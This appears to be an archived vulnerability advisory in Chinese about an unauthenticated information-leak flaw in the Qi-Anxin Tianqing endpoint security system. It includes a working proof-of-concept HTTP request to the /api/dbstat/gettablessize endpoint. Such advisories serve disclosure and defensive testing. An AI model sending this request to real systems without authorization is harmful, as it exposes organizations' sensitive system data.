---
title: 奇安信-天擎未授权访问漏洞gettablessize
cve: ''
severity: 中危
type: 信息泄漏
vendor: 奇安信
product: 奇安信天擎
published: '2021-04-30'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2021-2457.html
biupoc_url: https://poc.biu.life/ti/Wcq7P9wpbNIf3FrUasVX0Vg99nPNjL2C1iUNqLOQOwnfyuciRLl0Mcexo0i084aDGQOJI0JkDHIRzkOs-nrNbxvOCcDKQvQ5mrNixWE
references:
- https://www.ddpoc.com/DVB-2021-2457.html
---

# 奇安信-天擎未授权访问漏洞gettablessize

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Wcq7P9wpbNIf3FrUasVX0Vg99nPNjL2C1iUNqLOQOwnfyuciRLl0Mcexo0i084aDGQOJI0JkDHIRzkOs-nrNbxvOCcDKQvQ5mrNixWE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：信息泄漏
- **影响产品**：奇安信天擎
- **收录日期**：2021-04-30
- **PoC 状态**：Public

## 描述

奇安信终端安全管理系统是面向政企单位推出的一体化终端安全产品解决方案。该产品集防病毒、终端安全管控、终端准入、终端审计、外设管控、EDR等功能于一体，兼容不同操作系统和计算平台，帮助客户实现平台一体化、功能一体化、数据一体化的终端安全立体防护。该设备存在未授权访问漏洞，黑客可以获取系统敏感信息。

## PoC

```http
GET /api/dbstat/gettablessize HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Language: zh-CN,zh;q=0.9
Cookie: 
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.5304.88 Safari/537.36
```

独立文件：[`pocs/2021/2021_奇安信-天擎未授权访问漏洞gettablessize.http`](../../pocs/2021/2021_奇安信-天擎未授权访问漏洞gettablessize.http)


## 参考链接

- https://www.ddpoc.com/DVB-2021-2457.html
